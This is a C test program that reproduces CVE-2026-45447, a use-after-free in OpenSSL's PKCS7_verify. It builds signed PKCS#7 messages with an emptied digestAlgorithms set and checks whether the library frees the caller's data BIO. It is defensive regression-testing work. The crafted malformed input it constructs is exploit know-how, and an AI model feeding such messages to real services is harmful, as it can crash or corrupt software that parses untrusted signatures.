/*
 * seal: CVE-2026-45447 reproducer for the OpenSSL the cryptography wheels
 * statically bundle.
 *
 * A PKCS#7 SignedData whose digestAlgorithms is an empty SET makes
 * PKCS7_dataInit() push no digest BIOs and hand back the caller's indata BIO
 * itself as p7bio. The unfixed PKCS7_verify() cleanup (BIO_pop() then
 * BIO_free_all(p7bio)) therefore frees indata, which the caller still owns
 * and releases afterwards: a use-after-free. Linked against an
 * ASan-instrumented libcrypto, the unpatched library aborts with
 * heap-use-after-free in the caller's BIO_free(indata); the patched library
 * must leave indata to the caller and exit 0.
 *
 * The messages are signed in-process with a throwaway self-signed key and
 * then DER-encoded and decoded again, so PKCS7_verify() sees exactly what a
 * receiver would parse off the wire. Signer chain checks are skipped
 * (PKCS7_NOVERIFY) because they are not what this test is about.
 *
 * Exit status: 0 not vulnerable, 1 vulnerable or misbehaving, 2 setup error.
 */
#include <stdio.h>
#include <string.h>
#include <openssl/bio.h>
#include <openssl/err.h>
#include <openssl/evp.h>
#include <openssl/objects.h>
#include <openssl/pkcs7.h>
#include <openssl/x509.h>

static const char content[] = "CVE-2026-45447 signed content\r\n";

/* How many times the library called BIO_free() on the caller's indata. */
static int indata_frees;

static long watch_indata(BIO *b, int oper, const char *argp, size_t len,
                         int argi, long argl, int ret, size_t *processed)
{
    (void)b;
    (void)argp;
    (void)len;
    (void)argi;
    (void)argl;
    (void)processed;
    if (oper == BIO_CB_FREE)
        indata_frees++;
    return ret;
}

static int setup_error(const char *what)
{
    printf("SETUP ERROR: %s\n", what);
    ERR_print_errors_fp(stdout);
    return 2;
}

static int make_signer(EVP_PKEY **pkey, X509 **cert)
{
    X509_NAME *name;

    *pkey = EVP_EC_gen("P-256");
    *cert = X509_new();
    if (*pkey == NULL || *cert == NULL)
        return 0;
    name = X509_get_subject_name(*cert);
    return X509_set_version(*cert, X509_VERSION_3)
        && ASN1_INTEGER_set(X509_get_serialNumber(*cert), 1)
        && X509_gmtime_adj(X509_getm_notBefore(*cert), 0) != NULL
        && X509_gmtime_adj(X509_getm_notAfter(*cert), 86400) != NULL
        && X509_NAME_add_entry_by_txt(name, "CN", MBSTRING_ASC,
                                      (const unsigned char *)"CVE-2026-45447 signer",
                                      -1, -1, 0)
        && X509_set_issuer_name(*cert, name)
        && X509_set_pubkey(*cert, *pkey)
        && X509_sign(*cert, *pkey, EVP_sha256()) > 0;
}

/*
 * Sign content (detached or embedded) and DER-encode the result. With
 * empty_digest_algs the SignedData digestAlgorithms SET is emptied before
 * encoding, which is the attacker-controlled input of CVE-2026-45447.
 */
static unsigned char *sign_der(X509 *cert, EVP_PKEY *pkey, int detached,
                               int empty_digest_algs, int *derlen)
{
    BIO *data = BIO_new_mem_buf(content, (int)(sizeof(content) - 1));
    PKCS7 *p7 = NULL;
    unsigned char *der = NULL;

    *derlen = 0;
    if (data != NULL)
        p7 = PKCS7_sign(cert, pkey, NULL, data,
                        PKCS7_BINARY | (detached ? PKCS7_DETACHED : 0));
    BIO_free(data);
    if (p7 == NULL)
        return NULL;
    if (empty_digest_algs) {
        STACK_OF(X509_ALGOR) *md_algs = p7->d.sign->md_algs;

        while (sk_X509_ALGOR_num(md_algs) > 0)
            X509_ALGOR_free(sk_X509_ALGOR_pop(md_algs));
    }
    *derlen = i2d_PKCS7(p7, &der);
    PKCS7_free(p7);
    return *derlen > 0 ? der : NULL;
}

/*
 * Decode der like a receiver, then PKCS7_verify() it. Detached messages are
 * verified against a caller-owned indata BIO, embedded ones with none.
 * Returns 0 when the verdict is as expected and the library never freed
 * indata.
 */
static int verify_case(const char *name, const unsigned char *der, int derlen,
                       int detached, int empty_digest_algs, int expect_ok)
{
    const unsigned char *p = der;
    PKCS7 *p7 = d2i_PKCS7(NULL, &p, derlen);
    X509_STORE *store = X509_STORE_new();
    BIO *indata = NULL;
    int n_md, ok, bad = 0;

    if (p7 == NULL || store == NULL || !PKCS7_type_is_signed(p7)) {
        PKCS7_free(p7);
        X509_STORE_free(store);
        return setup_error(name);
    }
    n_md = sk_X509_ALGOR_num(p7->d.sign->md_algs);
    printf("case \"%s\": %d digestAlgorithms on the wire, %s content\n",
           name, n_md < 0 ? 0 : n_md, detached ? "detached" : "embedded");
    if ((n_md <= 0) != (empty_digest_algs != 0)) {
        PKCS7_free(p7);
        X509_STORE_free(store);
        return setup_error("decoded digestAlgorithms do not match the case");
    }
    if (detached) {
        indata = BIO_new_mem_buf(content, (int)(sizeof(content) - 1));
        if (indata == NULL) {
            PKCS7_free(p7);
            X509_STORE_free(store);
            return setup_error("indata BIO");
        }
        BIO_set_callback_ex(indata, watch_indata);
    }

    indata_frees = 0;
    ok = PKCS7_verify(p7, NULL, store, indata, NULL, PKCS7_NOVERIFY);
    printf("case \"%s\": PKCS7_verify returned %d (expected %d)\n",
           name, ok, expect_ok);
    if (ok != expect_ok) {
        ERR_print_errors_fp(stdout);
        bad = 1;
    }
    ERR_clear_error();
    if (indata_frees != 0) {
        printf("case \"%s\": PKCS7_verify freed the caller-owned indata BIO\n",
               name);
        bad = 1;
    }

    /*
     * The caller owns indata and releases it, as PKCS7_verify(3) documents.
     * After the unfixed cleanup this is the use-after-free.
     */
    BIO_free(indata);
    X509_STORE_free(store);
    PKCS7_free(p7);
    if (!bad)
        printf("case \"%s\": ok\n", name);
    return bad;
}

int main(void)
{
    EVP_PKEY *pkey = NULL;
    X509 *cert = NULL;
    unsigned char *good_det, *good_emb, *evil_emb, *evil_det;
    int good_det_len, good_emb_len, evil_emb_len, evil_det_len;
    int bad = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("%s\n", OpenSSL_version(OPENSSL_VERSION));

    if (!make_signer(&pkey, &cert))
        return setup_error("signer key and certificate");
    good_det = sign_der(cert, pkey, 1, 0, &good_det_len);
    good_emb = sign_der(cert, pkey, 0, 0, &good_emb_len);
    evil_emb = sign_der(cert, pkey, 0, 1, &evil_emb_len);
    evil_det = sign_der(cert, pkey, 1, 1, &evil_det_len);
    if (good_det == NULL || good_emb == NULL || evil_emb == NULL
            || evil_det == NULL)
        return setup_error("PKCS7_sign");

    /* Controls: well-formed messages verify; indata stays with the caller. */
    bad |= verify_case("well-formed, detached", good_det, good_det_len,
                       1, 0, 1);
    bad |= verify_case("well-formed, embedded", good_emb, good_emb_len,
                       0, 0, 1);
    /*
     * Empty digestAlgorithms with no caller BIO: the cleanup must free the
     * library's own content BIO and nothing else; verification fails.
     */
    bad |= verify_case("empty digestAlgorithms, embedded", evil_emb,
                       evil_emb_len, 0, 1, 0);
    /* CVE-2026-45447: empty digestAlgorithms plus a caller-owned indata BIO. */
    bad |= verify_case("empty digestAlgorithms, detached (CVE-2026-45447)",
                       evil_det, evil_det_len, 1, 1, 0);

    OPENSSL_free(good_det);
    OPENSSL_free(good_emb);
    OPENSSL_free(evil_emb);
    OPENSSL_free(evil_det);
    X509_free(cert);
    EVP_PKEY_free(pkey);

    if (bad) {
        printf("RESULT: FAIL\n");
        return 1;
    }
    printf("RESULT: PASS - PKCS7_verify left indata to the caller in every case\n");
    return 0;
}
